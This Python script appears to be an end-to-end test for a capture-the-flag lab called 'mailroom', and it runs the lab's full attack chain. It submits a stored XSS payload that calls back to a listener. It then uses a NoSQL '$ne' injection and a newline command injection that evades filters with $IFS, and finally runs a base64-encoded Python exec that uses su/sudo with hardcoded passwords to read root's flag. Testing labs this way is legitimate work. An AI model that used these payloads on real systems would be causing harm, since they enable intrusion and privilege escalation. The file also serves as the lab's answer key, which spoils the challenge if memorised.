import os
import time
import json
import base64
import threading
import http.server
import urllib.request
import urllib.parse
import http.cookiejar

BASE_URL = os.environ.get("MAILROOM_URL", "http://127.0.0.1:8080")
CALLBACK_HOST = os.environ.get("CALLBACK_HOST", "172.17.0.1")
CALLBACK_PORT = int(os.environ.get("CALLBACK_PORT", "18081"))


def request(path, host=None, data=None, headers=None, opener=None):
    url = f"{BASE_URL}{path}"
    hdrs = dict(headers or {})
    if host:
        hdrs["Host"] = host
    body = None
    if data is not None:
        if isinstance(data, dict):
            body = urllib.parse.urlencode(data).encode("utf-8")
        elif isinstance(data, str):
            body = data.encode("utf-8")
        else:
            body = data
    req = urllib.request.Request(url, data=body, headers=hdrs)
    if opener:
        return opener.open(req, timeout=15)
    return urllib.request.urlopen(req, timeout=15)


def main():
    # 1. Public site health & pages
    for path in ["/health", "/", "/services", "/about", "/status", "/contact"]:
        with request(path) as resp:
            assert resp.status == 200, f"Expected 200 for {path}, got {resp.status}"
    print("[PASS] Public site pages and healthcheck")

    # 2. Git portal
    with request("/", host="git.mailroom.htb") as resp:
        assert resp.status == 200
        assert b"mailroom/staff-portal" in resp.read()
    with request("/mailroom/staff-portal", host="git.mailroom.htb") as resp:
        assert resp.status == 200
        assert b"/api/lookup" in resp.read()
    print("[PASS] Git portal repositories")

    # 3. Contact form Stored XSS -> reviewer bot callback
    hits = []

    class Handler(http.server.BaseHTTPRequestHandler):
        def do_GET(self):
            hits.append(self.path)
            self.send_response(200)
            self.end_headers()
            self.wfile.write(b"ok")

        def log_message(self, format, *args):
            pass

    server = http.server.HTTPServer(("0.0.0.0", CALLBACK_PORT), Handler)
    t = threading.Thread(target=server.serve_forever, daemon=True)
    t.start()
    try:
        xss_msg = f'<script>fetch("http://{CALLBACK_HOST}:{CALLBACK_PORT}/xss-hit")</script>'
        with request("/contact", data={"name": "E2E", "email": "e2e@example.com", "message": xss_msg}) as resp:
            assert resp.status == 200
        deadline = time.time() + 20
        while time.time() < deadline and "/xss-hit" not in hits:
            time.sleep(0.5)
        assert "/xss-hit" in hits, f"Expected reviewer bot XSS callback, got {hits}"
        print("[PASS] Contact Stored XSS & reviewer bot verified")
    finally:
        server.shutdown()
        server.server_close()

    # 4. Staff portal NoSQL lookup
    payload = json.dumps({"email": "tristan@mailroom.htb", "password": {"$ne": ""}}).encode("utf-8")
    with request("/api/lookup", host="staff.mailroom.htb", data=payload, headers={"Content-Type": "application/json"}) as resp:
        assert resp.status == 200
        info = json.loads(resp.read().decode("utf-8"))
        assert info.get("found") is True and info.get("username") == "tristan"
    print("[PASS] Staff portal NoSQL lookup")

    # 5. Staff login & /inspect -> user flag
    cj = http.cookiejar.CookieJar()
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
    with request("/login", host="staff.mailroom.htb", data={"email": "matthew@mailroom.htb", "password": "MatthewRelay#9941"}, opener=opener) as resp:
        assert resp.status == 200
        assert b"Staff Dashboard" in resp.read()

    with request("/inspect", host="staff.mailroom.htb", data={"host": "127.0.0.1\ncat$IFS/home/matthew/user.txt"}, opener=opener) as resp:
        assert resp.status == 200
        body = resp.read().decode("utf-8")
        assert "TTP{mailroom_user_matthew_8f3a1c2d}" in body
    print("[PASS] Staff inspect & user flag verified")

    # 6. Escalate to tristan -> sudo /bin/cat /root/root.txt -> root flag
    py_script = (
        "import pty,os,time;"
        "pid,fd=pty.fork();"
        "os.execvp('su',['su','-','tristan','-c','sudo /bin/cat /root/root.txt']) if pid==0 else None;"
        "time.sleep(0.5);"
        "os.write(fd,b'TristanMail2023!Secure\\n');"
        "out=b'';"
        "\nfor _ in range(10):\n"
        " try:\n  out+=os.read(fd,4096)\n except OSError:\n  break\n"
        " time.sleep(0.2)\n"
        "print(out.decode(errors='ignore'))"
    )
    b64 = base64.b64encode(py_script.encode()).decode()
    cmd = f"127.0.0.1\npython3$IFS-c$IFS'import\x20base64;exec(base64.b64decode(\"{b64}\"))'"
    # Avoid literal spaces in host parameter by using tab/IFS-safe encoding
    cmd = f"127.0.0.1\npython3$IFS-c$IFS\"import$IFS'base64';exec(__import__('base64').b64decode('{b64}'))\""
    cmd = f"127.0.0.1\npython3$IFS-c$IFS\"exec(__import__('base64').b64decode('{b64}'))\""
    with request("/inspect", host="staff.mailroom.htb", data={"host": cmd}, opener=opener) as resp:
        assert resp.status == 200
        body = resp.read().decode("utf-8")
        assert "TTP{mailroom_root_tristan_4e9b7a10}" in body, f"Root flag not found in output: {body[:400]}"
    print("[PASS] Root flag via tristan sudo verified")


if __name__ == "__main__":
    main()
